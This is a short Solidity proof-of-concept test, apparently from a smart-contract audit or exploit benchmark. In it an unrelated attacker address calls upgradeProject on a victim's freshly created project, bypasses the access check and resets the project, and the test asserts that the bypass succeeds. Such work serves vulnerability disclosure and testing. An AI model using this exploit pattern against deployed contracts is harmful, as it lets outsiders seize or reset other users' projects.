// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_579_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);

        // Victim creates a project but no proposal/deployment request.
        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();

        // Attacker, with no relationship to the project, resets it.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject access-control bypass failed");
    }
}
